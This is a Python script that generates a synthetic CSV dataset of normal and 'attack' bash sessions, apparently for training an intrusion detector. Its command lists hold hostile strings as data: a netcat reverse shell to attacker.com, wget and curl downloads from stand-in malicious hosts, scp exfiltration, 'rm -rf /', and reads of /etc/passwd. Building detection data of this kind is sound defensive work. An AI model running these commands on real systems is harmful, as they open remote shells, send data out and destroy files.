import random
import pandas as pd

# -------------------------------
# COMMAND LISTS (EXPANDED)
# -------------------------------

normal_commands = [
    "cd", "ls", "pwd", "git", "nano",
    "python", "mkdir", "touch", "echo", "cat file.txt",
    "cp file1 file2", "mv file1 file2",
    "grep 'error' log.txt", "head file.txt", "tail file.txt",
    "clear", "history", "whoami", "date"
]

malicious_commands = [
    "chmod 777 file.txt",
    "chmod 777 /etc/shadow",
    "wget http://malicious.com",
    "wget http://bad.com/malware.sh",
    "nc -e /bin/sh attacker.com",
    "nc attacker.com 4444",
    "cat /etc/passwd",
    "curl http://evil.com",
    "curl http://malicious.net",
    "rm -rf /",
    "scp data attacker.com:/tmp",
    "bash exploit.sh",
    "echo hacked > file.txt"
]

# -------------------------------
# SESSION GENERATION
# -------------------------------

def generate_normal_session():
    session_length = random.randint(8, 12)
    session = [random.choice(normal_commands) for _ in range(session_length)]
    return session


def generate_attack_session():
    session = []
    
    # Step 1: Normal activity (to look realistic)
    session += [random.choice(normal_commands) for _ in range(random.randint(3, 5))]
    
    # Step 2: Attack behavior (structured)
    attack_sequence = [
        "whoami",
        "cat /etc/passwd",
        random.choice(["wget http://malicious.com", "curl http://evil.com"]),
        random.choice(["chmod 777 file.txt", "chmod 777 /etc/shadow"]),
        random.choice(["nc -e /bin/sh attacker.com", "nc attacker.com 4444"]),
        random.choice(["rm -rf /", "scp data attacker.com:/tmp"])
    ]
    
    session += attack_sequence
    
    # Step 3: Shuffle slightly (adds realism)
    random.shuffle(session)
    
    return session

# -------------------------------
# CREATE DATASET (LARGE)
# -------------------------------

sessions = []
labels = []

# Normal sessions (more)
for _ in range(1000):
    sessions.append(generate_normal_session())
    labels.append(0)

# Attack sessions
for _ in range(500):
    sessions.append(generate_attack_session())
    labels.append(1)

# -------------------------------
# SAVE DATA
# -------------------------------

data = []

for i in range(len(sessions)):
    data.append([
        i,
        " ".join(sessions[i]),
        labels[i]
    ])

df = pd.DataFrame(data, columns=["session_id", "commands", "label"])

# Shuffle dataset (VERY IMPORTANT)
df = df.sample(frac=1, random_state=42).reset_index(drop=True)

df.to_csv("bash_dataset.csv", index=False)

# -------------------------------
# PRINT INFO
# -------------------------------

print("✅ FINAL DATASET CREATED!")
print("Total samples:", len(df))

print("\nClass Distribution:")
print(df["label"].value_counts())

print("\nSample Data:")
print(df.head())